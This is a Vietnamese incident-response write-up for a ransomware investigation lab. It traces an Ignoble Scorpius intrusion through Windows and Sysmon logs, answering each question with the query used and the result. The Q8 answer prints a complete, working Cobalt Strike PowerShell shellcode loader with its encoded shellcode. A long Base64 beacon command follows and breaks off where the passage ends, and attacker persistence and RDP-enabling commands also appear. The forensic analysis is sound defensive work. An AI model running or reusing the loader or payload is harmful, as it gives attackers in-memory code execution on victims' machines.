# Ignoble Scorpius APT

## Scenario

Your organization has fallen victim to a sophisticated ransomware attack involving [**BlackSuit Ransomware**](https://cyberdefenders.org/blueteam-ctf-challenges/blacksuit-ransomware/), attributed to the financially motivated threat actor group **Ignoble Scorpius**. This attack has encrypted critical files, causing significant operational disruptions. A ransom note has been deployed, demanding payment in cryptocurrency. Although the attackers have not indicated any data theft, they are using the encrypted files to pressure the organization into meeting their demands.

As part of the **Incident Response (IR)** team, your main priorities are to contain and mitigate the attack, identify the attack vector, and assess the full scope of the compromise. In addition, it is essential to analyze the **Tactics, Techniques, and Procedures (TTPs)** of **Ignoble Scorpius** to enhance defenses and prevent future intrusions.

### **Network Diagram**

- Below is a network infrastructure diagram, showing key systems and segments.

![image.png](image.png)

## Questions

### Initial Access

#### Q1: Identifying the source IP address of the attacker's machine is crucial for determining the attack's origin and tracking unauthorized access. What IP address was used for initial access to the DMZ machine (RDP Gateway), and what is the SID of the user account used to log in?

Đăng nhập RDP thường để lại `LogonType:10` trong event đăng nhập thành công 4624:

```jsx
event.code: 4624 and winlog.event_data.LogonType : 10
```

![image.png](image%201.png)

![image.png](image%202.png)

Phát hiện được event ghi nhận việc một phiên đăng nhập từ xa với IP bên ngoài mạng nội bộ được tạo thành công trên máy WS3 cho tài khoản local Administrator.

- Timestamp: `2025-01-29 11:15:34.536 UTC`
- Source IP:  `18.156.176.108`
- Target SID: `S-1-5-21-337128598-2364711288-4282874372-500`
- Subject SID: `S-1-5-18` (SID của `NT AUTHORITY\SYSTEM`)
- Process: `C:\Windows\System32\svchost.exe`

#### Q2: Determining the initial access timestamp and the attacker's entry method is essential for incident scoping and investigation. At what exact timestamp did the attacker gain initial access to the DMZ machine?

Chính là thời gian đăng nhập RDP thành công tìm được ở trên.

→ `2025-01-29 11:15`

#### Q3: To accurately classify and analyze the attacker's initial access method on the DMZ machine, consider how the use of compromised credentials could have facilitated unauthorized access. Mapping this activity to a standardized framework for detection engineering and threat hunting is essential. What is the MITRE ATT&CK technique ID associated with this initial access method?

Việc một credential legit của administrator bị lạm dụng để đăng nhập RDP vào hệ thống giống với Technique Valid Accounts trên MITRE ATT&CK.

![image.png](image%203.png)

→ `T1078`

#### Q4: The attacker initially attempted to access the foothold machine via RDP but lacked sufficient privileges to establish a graphical session. The first compromised account used in these failed RDP attempts was unable to gain interactive access. However, the attacker later switched to another compromised account, which was successfully authenticated and allowed further movement. What timestamp did the attacker successfully pivot from the DMZ to the internal domain?

Để tìm được event DMZ pivot sang các máy khác, ta sẽ dùng source IP của máy DMZ trong domain: `10.10.3.254`

```jsx
event.code: 4624 and source.ip: 10.10.3.254
```

![image.png](image%204.png)

Attacker lần đầu pivot vào `ws1` lúc `2025-01-29 11:23` với user là `gnunez` , `LogonType:3 (Network)`

#### Q5: Identifying the compromised account and its SID is key to understanding the attacker's privileges at this stage. Which account did the attacker use during initial access to deploy the beacon on the foothold machine, and what is its SID?

→ `gnunez, S-1-5-21-3865674213-28386648-2675066931-1127`

### Execution

#### Q6: During the attack, the adversary deployed an initial payload that served as the main executable within the compromised infrastructure. What is the full path of this first deployed payload?

Từ thông tin vừa tìm được, ta biết rằng tài khoản `gnunez` trên `ws1` đã bị compromised và được attacker đăng nhập vào `11:23`, đây sẽ là điểm pivot để mình điều tra, bắt đầu bằng Sysmon ID 1:

```jsx
agent.hostname: ws1 and event.code: 1 
and "@timestamp" > "2025-01-29T11:23:00.968Z" and winlog.event_data.CommandLine: *
```

![image.png](image%205.png)

![image.png](image%206.png)

![image.png](image%207.png)

Có rất nhiều lệnh `recon` và chạy tiến trình `rundll32.exe` được thực hiện với ParentImage là `Sys.exe` - một executable khả nghi, đây là initial payload đã deploy thành công của attacker.

#### Q7: The payload deployed in Q6 creates a child process that loads DLL modules. What is the process ID of this child process, and which DLL is the first one loaded by it?

Pivot bằng ProcessGUID của process `rundll32.exe` mà ta tìm được ở trên sang Sysmon ID 7:

```jsx
agent.hostname: ws1 and event.code: 7
and "@timestamp" > "2025-01-29T11:23:00.968Z" 
and winlog.event_data.ProcessGuid : "{c73af8d8-13ac-679a-4d0c-000000005100}"
```

![image.png](image%208.png)

`mscoree.dll` là Microsoft .NET Runtime Execution Engine, một DLL hệ thống liên quan đến việc khởi tạo và nạp môi trường thực thi .NET

-> `1916, mscoree.dll`

#### Q8: Understanding PowerShell patterns for lateral movement aids in identifying the C2 framework module used and enhances detection engineering by mapping the TTPs leveraged by threat actors. Which **C2 framework module** was used for lateral movement to the File Server (FS), Backup, and App Server?

```jsx
agent.hostname: backup and event.code: 1 
and "@timestamp" > "2025-01-29T11:23:00.968Z" and winlog.event_data.CommandLine: *
```

![image.png](image%209.png)

Bắt đầu từ máy Backup, tiến hành truy vấn Sysmon Event ID 1 (Process Creation) để tìm các process PowerShell được thực thi sau khi attacker đã di chuyển vào hệ thống.

```
agent.hostname: "backup"
and event.code: "1"
and @timestamp > "2025-01-29T11:23:00.968Z"
and winlog.event_data.CommandLine: *
```

Trong kết quả, phát hiện một lệnh PowerShell có command line được mã hóa. Đáng chú ý, process có `ParentImage` là:

```
C:\Windows\System32\services.exe
```

Đây là Windows Service Control Manager (SCM), thành phần quản lý việc cài đặt và khởi chạy Windows services.

Parent process này là dấu hiệu cho thấy PowerShell được khởi chạy trong ngữ cảnh thực thi service, thay vì được khởi chạy trực tiếp từ một phiên tương tác thông thường.

![image.png](image%2010.png)

Lệnh powershell được mã hóa 2 lần.

![image.png](image%2011.png)

Sau đó còn được nén gzip, dùng Gunzip ta thu được không phải một powershell thông thường mà là **`shellcode loader`** 

```jsx
Set-StrictMode -Version 2

$DoIt = @'
function func_get_proc_address {
	Param ($var_module, $var_procedure)		
	$var_unsafe_native_methods = ([AppDomain]::CurrentDomain.GetAssemblies() | Where-Object { $_.GlobalAssemblyCache -And $_.Location.Split('\\')[-1].Equals('System.dll') }).GetType('Microsoft.Win32.UnsafeNativeMethods')
	$var_gpa = $var_unsafe_native_methods.GetMethod('GetProcAddress', [Type[]] @('System.Runtime.InteropServices.HandleRef', 'string'))
	return $var_gpa.Invoke($null, @([System.Runtime.InteropServices.HandleRef](New-Object System.Runtime.InteropServices.HandleRef((New-Object IntPtr), ($var_unsafe_native_methods.GetMethod('GetModuleHandle')).Invoke($null, @($var_module)))), $var_procedure))
}

function func_get_delegate_type {
	Param (
		[Parameter(Position = 0, Mandatory = $True)] [Type[]] $var_parameters,
		[Parameter(Position = 1)] [Type] $var_return_type = [Void]
	)

	$var_type_builder = [AppDomain]::CurrentDomain.DefineDynamicAssembly((New-Object System.Reflection.AssemblyName('ReflectedDelegate')), [System.Reflection.Emit.AssemblyBuilderAccess]::Run).DefineDynamicModule('InMemoryModule', $false).DefineType('MyDelegateType', 'Class, Public, Sealed, AnsiClass, AutoClass', [System.MulticastDelegate])
	$var_type_builder.DefineConstructor('RTSpecialName, HideBySig, Public', [System.Reflection.CallingConventions]::Standard, $var_parameters).SetImplementationFlags('Runtime, Managed')
	$var_type_builder.DefineMethod('Invoke', 'Public, HideBySig, NewSlot, Virtual', $var_return_type, $var_parameters).SetImplementationFlags('Runtime, Managed')

	return $var_type_builder.CreateType()
}

[Byte[]]$var_code = [System.Convert]::FromBase64String('38uqIyMjQ6rGEvFHqHETqHEvqHE3qFELLJRpBRLcEuOPH0JfIQ8D4uwuIuTB03F0qHEzqGEfIvOoY1um41dpIvNzqGs7qHsDIvDAH2qoF6gi9RLcEuOP4uwuIuQbw1bXIF7bGF4HVsF7qHsHIvBFqC9oqHs/IvCoJ6gi86pnBwd4eEJ6eXLcw3t8eagxyKV+EuNJY0sjMyMjS9zcJCNJI0t7h3DG3PZzyosjIyN5EupycksjkycjSyOTJyNJIkklSSBxS2ZT/Pfc9nOoNwdJI3FLC0xewdz2puNXTUkjSSNJI6rFoOUnqsGg4SuoXwcvSSN1SSdxdEuOvXyY3PaodwczSSN1SyMDIyNxdEuOvXyY3Pam41c3qG8HJ6gnByLrqicHqHcHMyLhyPSoXwcvdEvj2f7f3PZ0S+W1pHHc9qgnB6hvBysa4lckS9OWgXXc9txHBzPLcNzc3H9/DX9TSlNGf1BXQldWUHxFRSMZ/UuS')

for ($x = 0; $x -lt $var_code.Count; $x++) {
	$var_code[$x] = $var_code[$x] -bxor 35
}

$var_va = [System.Runtime.InteropServices.Marshal]::GetDelegateForFunctionPointer((func_get_proc_address kernel32.dll VirtualAlloc), (func_get_delegate_type @([IntPtr], [UInt32], [UInt32], [UInt32]) ([IntPtr])))
$var_buffer = $var_va.Invoke([IntPtr]::Zero, $var_code.Length, 0x3000, 0x40)
[System.Runtime.InteropServices.Marshal]::Copy($var_code, 0, $var_buffer, $var_code.length)

$var_runme = [System.Runtime.InteropServices.Marshal]::GetDelegateForFunctionPointer($var_buffer, (func_get_delegate_type @([IntPtr]) ([Void])))
$var_runme.Invoke([IntPtr]::Zero)
'@

If ([IntPtr]::size -eq 8) {
	start-job { param($a) IEX $a } -RunAs32 -Argument $DoIt | wait-job | Receive-Job
}
else {
	IEX $DoIt
}

```

Script thu được có thể chia thành năm giai đoạn:

| Giai đoạn | Thành phần | Chức năng |
| --- | --- | --- |
| 1 | `func_get_proc_address` | Resolve địa chỉ Windows API trong DLL |
| 2 | `func_get_delegate_type` | Tạo delegate động để gọi native API |
| 3 | `FromBase64String()` và `-bxor 35` | Giải mã shellcode |
| 4 | `VirtualAlloc` và `Marshal.Copy` | Cấp phát vùng nhớ và chép shellcode vào memory |
| 5 | `GetDelegateForFunctionPointer` và `Invoke` | Thực thi shellcode thông qua function pointer |

Một số đoạn code đáng chú ý:

**Dynamic API resolution:**

```
func_get_proc_address kernel32.dll VirtualAlloc
```

Hàm này sử dụng reflection để tìm địa chỉ API `VirtualAlloc` trong `kernel32.dll`.

**Memory allocation:**

```
$var_buffer = $var_va.Invoke(
    [IntPtr]::Zero,
    $var_code.Length,
    0x3000,
    0x40
)
```

Trong đó:

- `0x3000`: `MEM_COMMIT | MEM_RESERVE`.
- `0x40`: `PAGE_EXECUTE_READWRITE`.

Vùng nhớ được cấp phát có quyền đọc, ghi và thực thi.

**Shellcode execution:**

```
[System.Runtime.InteropServices.Marshal]::Copy(
    $var_code,
    0,
    $var_buffer,
    $var_code.length
)

$var_runme = [System.Runtime.InteropServices.Marshal]::GetDelegateForFunctionPointer(
    $var_buffer,
    (func_get_delegate_type @([IntPtr]) ([Void]))
)

$var_runme.Invoke([IntPtr]::Zero)
```

Đoạn code thực hiện sao chép shellcode vào vùng nhớ vừa cấp phát và gọi thực thi thông qua function pointer.

Bên trong loader có một payload khác được mã hóa Base64 và XOR.

```
[Byte[]]$var_code = [System.Convert]::FromBase64String('<Base64 payload>')

for ($x = 0; $x -lt $var_code.Count; $x++) {
    $var_code[$x] = $var_code[$x] -bxor 35
}
```

Giá trị `35` trong PowerShell là số thập phân, tương đương `0x23` trong hexadecimal.

Quá trình giải mã gồm:

```
Base64 Decode
      |
      v
XOR 0x23
      |
      v
Raw Binary / Shellcode
```

![image.png](image%2012.png)

Kết quả thu được là dữ liệu binary, không phải source code có thể đọc trực tiếp.

Khi kiểm tra các chuỗi có thể đọc được trong payload, phát hiện:

```
\\.\pipe\status_ff
```

Đây là một Windows named pipe path. Chuỗi này được giữ lại làm indicator để đối chiếu với các hoạt động liên quan đến named pipe trong quá trình điều tra.

Các đặc điểm của PowerShell loader được đối chiếu với kỹ thuật triển khai Cobalt Strike Beacon.

Một số dấu hiệu đáng chú ý gồm:

- Dynamic API resolution thông qua `GetProcAddress`.
- Tạo delegate bằng .NET Reflection.Emit.
- Base64 và XOR decoding.
- Memory allocation với quyền `PAGE_EXECUTE_READWRITE`.
- Thực thi shellcode trực tiếp trong memory.

Cấu trúc loader này tương đồng với PowerShell Cobalt Strike Beacon loader được Tony Lambert phân tích trong bài viết: [`Inspecting PowerShell Cobalt Strike Beacon`](https://forensicitguy.github.io/inspecting-powershell-cobalt-strike-beacon/)

Sau khi xác định Cobalt Strike, tiếp tục phân tích Windows Service telemetry để tìm cơ chế lateral movement được sử dụng.

Tìm Event ID 7045 (A service was installed in the system) trên ba máy đích.

![image.png](image%2013.png)

| Host | Service Name |
| --- | --- |
| Backup | `5d9cd6c` |
| File Server | `2e1af87` |
| App Server | `28fd2e4` |

Cả ba sự kiện đều có cấu trúc Service ImagePath tương đồng:

```
%COMSPEC% /b /c start /b /min powershell -nop -w hidden -encodedcommand <Base64>
```

Điểm quan trọng là service không được cấu hình để chạy một Service EXE artifact riêng biệt. Thay vào đó, service khởi chạy command interpreter để thực thi một PowerShell one-liner chứa payload đã mã hóa.

Đối chiếu với tài liệu Cobalt Strike User Guide, phần **Post-Exploitation → Lateral Movement → Jump Modules**:

![image.png](image%2014.png)

Cấu trúc ImagePath thu thập được trên cả ba máy phù hợp với mô tả của Jump Module `psexec_psh`.

Dựa trên quá trình điều tra:

1. Sysmon Event ID 1 trên Backup ghi nhận PowerShell được thực thi với parent process liên quan đến Windows Service Control Manager.
2. Phân tích payload cho thấy cấu trúc PowerShell shellcode loader tương đồng với Cobalt Strike Beacon.
3. Windows Event ID 7045 trên FS, Backup và App Server ghi nhận các service có ImagePath sử dụng cùng cấu trúc PowerShell one-liner.
4. Đối chiếu với tài liệu Cobalt Strike cho thấy cơ chế này phù hợp với Jump Module sử dụng Windows Service để thực thi PowerShell one-liner.

**→ `psexec_psh` -** Đây là module Cobalt Strike được sử dụng để thực hiện lateral movement tới File Server, Backup Server và App Server.

### Persistence

#### Q9: Understanding how the attacker maintains persistent access is crucial for identifying long-term threats and preventing further compromise. What is the MITRE ATT&CK technique ID associated with this persistence method, and what is the full file path of the executable used to establish persistence on the WS1 machine?

Attacker thường cài đặt một Service hoặc Scheduled Task trên máy để có được persistence, ta sẻ thử điều tra 4697 và 4698 xem có tìm được gì không:

```jsx
agent.hostname: ws1 and event.code: (4697 or 4698)
```

![image.png](image%2015.png)

Đáng chú ý là có một task tên `\Update` được cấu hình để chạy hàng ngày dưới danh tính `CORP\gnunez`, sử dụng interactive logon token và quyền thông thường. Tuy nhiên có một phát hiện quan trọng:

```jsx
<Exec>
    <Command>
    C:\Windows\System32\spool\drivers\color\credwiz.exe
    </Command>
</Exec>
```

`credwiz.exe` là tên của một tiện ích Windows hợp lệ liên quan đến Credential Backup/Restore.

Tuy nhiên, đường dẫn này đáng nghi:

- Đường dẫn nằm trong `spool\drivers\color`, không phải vị trí thông thường của `credwiz.exe` là `C:\Windows\System32\credwiz.exe`.
- Task sử dụng tên chung chung `Update`, dễ hòa lẫn với những task hợp lệ.

Đây là dấu hiệu có khả năng masquerading.

→ `T1053, C:\Windows\System32\spool\drivers\color\credwiz.exe`

#### Q10: The attacker is utilizing various techniques to maintain access to domain machines. What is the MITRE ATT&CK sub-technique ID used to achieve persistence, and what is the full file path of the executable deployed for persistence on the Domain Controller?

Điều tra process trên DC01:

```jsx
agent.hostname: DC01 and event.code: 1 
and "@timestamp" > "2025-01-29T11:23:00.968Z" and winlog.event_data.CommandLine: *

```

![image.png](image%2016.png)

Có một process với image là `sc.exe` - Tool quản lý Windows Services với Parent là lệnh powershell bị mã hóa.

Service được cấu hình chạy dưới tài khoản:

```
NT AUTHORITY\SYSTEM
```

Đây là một security context có đặc quyền rất cao trên Windows.

Do đó, nếu executable độc hại được thực thi thành công dưới service này, attacker có thể duy trì khả năng thực thi với quyền SYSTEM.

![image.png](image%2017.png)

→ `T1543.003, C:\Windows\System32\ras\Coremessaging.exe`

### Credential Access & Privilege Escalation

#### Q11: The attacker appears to have attempted multiple credential access methods targeting the Active Directory environment before executing lateral movement to the domain controller. What is the MITRE ATT&CK technique ID of the first credential access method used, and what is the account name involved?

```jsx
agent.hostname: DC01 and event.code: "4768" and winlog.event_data.PreAuthType: "0"
```

![image.png](image%2018.png)

Trong Kerberos:

- Thông thường client phải thực hiện pre-authentication trước khi nhận TGT.
- Với tài khoản không yêu cầu Kerberos pre-authentication, client có thể yêu cầu TGT mà không cần bước này.
- Kẻ tấn công có thể thu thập AS-REP response để thực hiện offline password cracking.

Đây là kỹ thuật `T1558.004` - Steal or Forge Kerberos Tickets: AS-REP Roasting

→ `T1558.004, svc-legacyapp`

#### Q12: The attacker utilized a service account for lateral movement from WS1. Before executing the movement, the attacker requested the account’s credentials or tickets. At what timestamp did this request take place?

Từ câu trước ta đã biết lab có lỗ hổng cấu hình xác thực Kerberos rất yếu mã hóa ticket bằng RC4 , `TicketEncryptionType=0x17` , từ thông tin này ta sẽ điều tra 4769 - Kerberos service ticket requests:

```jsx
event.code: 4769 and winlog.event_data.TicketEncryptionType: "0x17"
```

![image.png](image%2019.png)

Attacker đã thành công lấy được credential của cả `svc-fileshare` và `svc-backup` vào `12:18` 

→ `2025-01-29 12:18`

#### Q13: Identifying the account used for lateral movement is essential for understanding the attacker's privilege escalation strategy and tracking their movement within the network. What account did the attacker use to perform lateral movement from WS1?

→ `svc-fileshare`

#### Q14: What is the MITRE ATT&CK sub-technique ID for the previous credential access method, and what is the full file path used to store the output of the credential access?

![image.png](image%2020.png)

Ta sẽ tìm ID 11 File Creation và đặt timestamp sau sự kiện TGS ở câu trước rồi tìm những event cũ nhất:

```jsx
agent.hostname: ws1 and event.code: 11 
and "@timestamp" > "2025-01-29T12:18:00.968Z" and winlog.event_data.TargetFilename : *
```

![image.png](image%2021.png)

Một file `2.txt` được tạo gần như ngay lập tức trong `C:\Users\Public\` sau khi attacker request TGS thành công.

→  `T1558.003, C:\Users\Public\2.txt`

#### Q15: The attacker sought to gain higher privileges after landing on the domain controller. What is the Process ID (PID) used for Credential Access on the domain controller, and what was the granted access associated with it?

Câu hỏi này hướng tới việc tìm PID được dùng cho Credential Access và priviliege của tiến trình đó, dựa vào bối cảnh lab attacker đã khai thác Kerberos, ta sẽ chuyển tiếp điều tra xem attacker có khai thác gì tới `lsass.exe`hay không.

Đặc điểm khi `lsass.exe` được truy cập thì Sysmon sẽ ghi lại logs ID 10 - Process Access cùng với thông tin GrantedAccess của tiến trình đó.

```jsx
agent.hostname: DC01 and event.code: 10 
and "@timestamp" > "2025-01-29T11:23:00.968Z"
```

![image.png](image%2022.png)

- `rundll32.exe` PID 6508 đã truy cập LSASS với `GrantedAccess:0x1010`
- `0x1010` là quyền truy cập bao gồm `PROCESS_QUERY_LIMITED_INFORMATION` và `PROCESS_VM_READ`
- `PROCESS_VM_READ` cho phép đọc bộ nhớ của process đích.

→ `6508, 0x1010`

#### Q16: The previous credential access attempt allowed the attacker to obtain the credentials of an account later used for ransomware execution. What is the fully qualified domain name (FQDN) of the user account associated with this execution?

![image.png](image%2023.png)

Dựa vào hành vi khi tìm File Creation của WS01, hàng loạt file `readme.blacksuit.txt` được tạo sau khi bị access thì có thể xác định được ransomware extension để tiếp tục điều tra.

![image.png](image%2024.png)

Tuy nhiên ta Image sinh ra các file này (Ransomware payload) thì lại không được ghi lại, vậy nên ta sẽ điều tra ID 11 trên mọi hostname có xuất hiện `readme.blacksuit.txt` với Image loại trừ `System`

```jsx
event.code: 11 and "@timestamp" > "2025-01-29T12:18:00.968Z" and winlog.event_data.TargetFilename : *blacksuit*
```

![image.png](image%2025.png)

![image.png](image%2026.png)

Vậy ransomware payload là `C:\Users\bfsvc.exe` , được execute từ user `CORP\fward` trên hostname `appserver` bắt đầu vào `Jan 29, 2025 @ 16:44:20.661` 

### Defense Evasion

#### Q17: What is the Process ID (PID) into which the attacker injected their beacon on the Domain Controller to evade detection?

Bắt đầu ta sẽ điều tra ID 1 trên DC01:

```jsx
agent.hostname: DC01 and event.code: 1
and "@timestamp" > "2025-01-29T11:23:00.968Z" and winlog.event_data.CommandLine: *
```

![image.png](image%2027.png)

Có một vài Command Line đã bị encoded, ta sẽ giải mã trước để xem timeline được rõ hơn:

| Timestamp | Command Line |
| --- | --- |
| 13:45:29.188 | `C:\Windows\System32\rundll32.exe` |
| 13:51:13.703 | `cmd.exe /C systeminfo` |
| 13:51:13.742 | `systeminfo` |
| 13:51:13.796 | `wmiprvse.exe -secured -Embedding` |
| 13:51:15.309 | `wmiprvse.exe -secured -Embedding` |
| 13:52:44.841 | `cmd.exe /C tasklist /v` |
| 13:52:44.901 | `tasklist /v` |
| 13:55:13.374 | `cmd.exe /C qwinsta` |
| 13:55:13.405 | `qwinsta` |
| 14:00:33.987 | `C:\Windows\System32\rundll32.exe` |
| 14:17:32.931 | `IPowerShell -Command { Set-ItemProperty -Path 'HKLM:\System\CurrentControlSet\Control\Terminal Server' -Name 'fDenyTSConnections' -Value 0; Enable-NetFirewallRule -DisplayGroup 'Remote Desktop' }` |
| 14:23:36.081 | `cmd.exe /k "C:\PerfLogs\Exec.bat"` |
| 14:23:36.130 | `powershell.exe -ExecutionPolicy Bypass -NoProfile -File "C:\PerfLogs\Get-DataInfo.ps1" -GrubType "all"` |
| 14:23:52.777 | `wmiprvse.exe -secured -Embedding` |
| 14:36:59.611 | `C:\Windows\Temp\h.exe -c All --outputdirectory C:\Windows\Temp --zippassword "P@$$w0rd"` |
| 14:46:08.955 | `sc create svc-app binPath= "C:\Windows\System32\ras\Coremessaging.exe" start= auto DisplayName= "Core Messaging Service" obj= LocalSystem` |
| 14:53:07.959 | `sc.exe create svc-app binPath= "C:\Windows\System32\ras\Coremessaging.exe" start= auto "DisplayName=" "Core Messaging Service" obj= "LocalSystem"` |
| 14:53:08.343 | `sc.exe create svc-app binPath= C:\Windows\System32\ras\Coremessaging.exe start= auto DisplayName= "Core Messaging Service" obj= LocalSystem` |
| 15:27:26.771 | `IPowerShell -Command { Set-ItemProperty -Path 'HKLM:\System\CurrentControlSet\Control\Terminal Server' -Name 'fDenyTSConnections' -Value 0; Enable-NetFirewallRule -DisplayGroup 'Remote Desktop' }` |
| 15:29:59.336 | `csrss.exe ObjectDirectory=\Windows SharedSection=1024,20480,768 Windows=On SubSystemType=Windows ServerDll=basesrv,1 ServerDll=winsrv:UserServerDllInitialization,3 ServerDll=sxssrv,4 ProfileControl=Off MaxRequestThreads=16` |
| 15:30:23.480 | `C:\Windows\System32\mstsc.exe` |
| 15:30:23.892 | `C:\Windows\System32\mstsc.exe` |
| 15:35:46.238 | `C:\Windows\System32\mstsc.exe` |

![image.png](image%2028.png)

Vào `14:00` ghi lại một process với ParentImage là `svchost.exe` - PID `2448`, trùng hoàn toàn với process cha của tiến trình `rundll32.exe` đã process access tới `lsass.exe` mà ta tìm được trước đó. Hành vi ở ID 1 này cũng tương tự, sau khi tiến trình này chạy thì một vài tiến trình con khác cũng được khởi chạy theo.

→ `2448`

#### Q18: During the investigation, you identified the process that was injected to enable the transfer of the ransomware executable to the **App Server.** What is the Process ID (PID) of this **target process**, and what is the **remote Thread ID** associated with it at the time of injection?

Câu này cần chuyển sang Sysmon ID 8 **-** CreateRemoteThread, hỏi đồng thời PID của process đích và Remote Thread ID được tạo bên trong process đó, host là `appserver`

```jsx
agent.hostname: appserver and event.code: 8
and "@timestamp" > "2025-01-29T11:23:00.968Z"
```

![image.png](image%2029.png)

`powershell.exe (PID 5028)` → `CreateRemoteThread` → `spoolsv.exe (PID 1696)` → `Remote Thread ID: 3960` 

#### Q19: During lateral movement to the Domain Controller, the attacker modified the named pipe name, deviating from the C2 framework's default convention for this technique. What is the name of the pipe used in this movement?

Câu này thì tìm Sysmon liên quan tới pipe: ID 17 (Pipe Created) và ID 18 (Pipe Connected) trên DC01:

```jsx
agent.hostname: DC01 and event.code: (17 or 18)
and "@timestamp" > "2025-01-29T11:23:00.968Z"
```

![image.png](image%2030.png)

Theo nghiên cứu của Lexfo về Cobalt Strike: [https://blog.lexfo.fr/cobalt-strike-investigation-part-2.html](https://blog.lexfo.fr/cobalt-strike-investigation-part-2.html)

- SMB Beacon mặc định sử dụng named pipe theo convention `\\msagent_##`.
- PowerShell payload staging sử dụng convention `\\.\pipe\status_##`.

→ `\pipe\mojo.12780.15432.8094946700812862752`

Đây là named pipe được ghi nhận gắn với `rundll32.exe` trong chuỗi hoạt động lateral movement đến DC01.

#### Q20: The attacker appears to have used the same technique but with different methods, renaming the pipe to resemble common Windows system pipe names to evade detection. What is the pipeline name used for lateral movement to the Backup Server?

Tương tự câu trên:

```jsx
agent.hostname: backup and event.code: (17 or 18)
and "@timestamp" > "2025-01-29T11:23:00.968Z"
```

![image.png](image%2031.png)

Truy vết ngược lại lệnh powershell này thì chính là lệnh deploy Cobalt Strike Beacon tìm được ở câu 8: 

```jsx
JABzAD0ATgBlAHcALQBPAGIAagBlAGMAdAAgAEkATwAuAE0AZQBtAG8AcgB5AFMAdAByAGUAYQBtACgALABbAEMAbwBuAHYAZQByAHQAXQA6ADoARgByAG8AbQBCAGEAcwBlADYANABTAHQAcgBpAG4AZwAoACIASAA0AHMASQBBAEEAQQBBAEEAQQBBAEEALwA2ADEAVwBiAFgAUABhAE8AQgBEACsASABIADYARgBQAG0AVABHADkAaABRAG8AQwBXAGsAYQBlAHQATwBaADgAbwA0ADUASQBEAFEAbQBDAFMAMQBsAEcAQwBIAEwAeABFAFIAWQBJAE0AawBHAHAAKwAxAC8AdgA1AFcATgBLAGIAMABtAGQANQAyADUAeQB3AHcAVABXAGQAcABkADcAVAA3ADcANwBLADQAYwBxAGcAcQBPAEUAagA1AFIAZgBlADUAUwBWAEwAaQBqAFEAdgBvADgAUQBPAGUANQAzAEcAbQBEADIAdwBxADkAUgB4ACsATQBuAEIAYwBHAFIATwBsAHQAdgBaAGcAdABxAEoAcQB0AEIAUwBjAHoANwBMAHEAQwBTAG8AbQArADUAawA2AEcAVwBPAEEAVgBNAGsAOABqAEwARwBZAHIANwBvAGEATQA1AGwASAB5AG8AUQBXAHAARwB3AHAAcQBuAFoAegBrAFQAcABLAHQATQBKAEQAWQBvADcATQBBAEsAegArAGkAcwB4AFYAVgBEADkAeQBWAGMASgBFADUAcQBhADcAWABEAGIANwBDAGYAagBCADkAOQA2ADQAZQBDAGsARQBEAGwAWAA0AFgAMgAxAFIAVgBwAGEAUwByAE8AZgBPAHAATgBDADMAMABEAGQAMAAvAFUARQBFAEwAMQAvAE0AbABKAFEAcAA5AFIAYQBlAHoAWQBwAHYAeABPAFcAWgA3AHMAYgBpAE8AeQBRAE0ARQBWAEEAMQBjAGYAZABiAGoAQgBPAHMASQBpAHMANgBhACsAYwBvADAAdgBuAHcAeAByAEUAbgBoAGIARgBwAHMAYgBrAEwATQBwAEcAawA0AHMAVgBSADAAVgBYAFEAWgBNAHkAegAwADMAZABJAFgAagB1AEkAMQBOAFkAMgArAFQAdwBTAFgAMwBGAFAARgBlAHoAOABvAG4AeABkAHYARQArADgASABpAGYAUAA5ADEASABmAEQAMgBrAGUAMgBXAEcATwBJADQAKwBVAGcAdABkAFYAVQB4AHoAUgBnAE8AUQBSAHMAcQBpAG0ARwBSAGgANQBOADkASAAyAFQANgBSAFIAOQBPAEgAaAB6AEUAdwBiAEsAWAA5AEcAaQBIAFMAZwBxACsATgBxAGgASQB2AEkASgBsAGMAVQBPAEQAbAB4AEcAYgA2AGcASABhAG8AYQBFADkAQQBVAEwAdwB3AEkAbgBCAEYAVwBoAEMARgBEAG0AQwArAGgARgAvAEoARwBhAHAAMABIAEkAVwBCADcAcwBUAG4ANwBYADcAdABRAGMAMABHADAARwA3AHUAOABxAG0AYwBkAEsASQBEAFYAVQB3AHMAcgB2AE8AZgBFADcAYwBQAFEAVAAzAHEAVABtAEkASgB4AGYAdgBEADgAaQBsAHcAVgAvAHYAeABEAE0AeQBuADMAUABQAFUATgBWAGwAegBLADYAdwBJAHIATwBGAE8AQgA3AHgATgBYAGMAeQBjAGsAawBXAFYASwBJAHgAeAB4AHkANgBTAGQANgA3ADEARQBwAGoALwByAGcAQgBGAFoAYwB4AEQAcQBkAEkAeABGAFMAYQAvAG8AagBQACsAbQAxAG0AYQBiAE0AdgAyAGoAbwBMAE4AUABhADYANgBUAHAAUwBmADEANABqAHkAWgAzADMASABlAG4AdQBSAE0AcgB0ADIAZQBQADMAcAAvAE4AUQA1ACsANQBWAE8AagB6AGwANgB1AGgAUQBUADAALwBvAEkAMAA0AHcAQwB1AGYAWgBJAFEAMwBuADgAcwBaADkAUgBoAE4AOABDAGgAbQBZAGcAUAB3ADAAegBUADIAQgA5AFIAdAA3AE4ARQB4AE4ASwBDAFQAWAA5AFcAYQBLADEAOABkAGQARwB1AHAAYwAxAFUAQwBlAFoAZgBnAEYAVgBEAEMAKwB0AG0AWgBOAEkAZQBtAFkAUQBkADkAdQBnAEwAOAAwAG0AKwBnADYAYQBrAEgAWgBVAFkAegA2AFgAMQBwAHgAZABuAHQAKwBsAHQAegB1AGMANgB3AGwASABrADAARABLAEgATwBTAFIANAA1AEYARABQAHEANQBsAEUAMQBrAFAANwArAHEAQgBvAHEAbgBpAHkATgBIACsANwAyAFEANgBaADgAZwBxAFgASwB6AEUAMgB0AFoAeQBEAGQAWAAxADMAbgBBAFYAUgBNAFMAQwBDADcAQQBNAFAASQBXAFYAUABpAFkANgBaAFIAeQBhAE8ATwA3ADkASgBhADcAUABpAEwAegBBAFgAagBXAFUAegBxAG0ARABFAG8ATwBiAEEAVQBRAFUANQBnAFIAMgBQAGgASwBNADAAWgA0AGUAYgAvAHoAZwArAHIANgBGAEIAbAByADkAYQBNAHIAawBBADYANgBVAEkAdABoAGgAZgBRAGMALwBZAFYAbABkAEEATgBMADYAaAByAC8ASQBQAGIAVwBaADIAawBSAGEARwB4AHkAawBBADYAYwBoAG8ASQA0AEQAQwB1ADgAdQBqAE8ARgB3AHIANgBtAHAASAAvAGgAWABqAC8AegBiADIAZgBXADgAeABQAGIAdABZAEYAMwBTAGYAUwBUAEEAcAB4AFUAbwB1AFYATABwAGQARQBrAHUAagBoADgAdgA2AEEAWgBZAEsAYwBVAEkAQgBhAFMALwBCAFYARABVAHQANgBlAGUARQBrA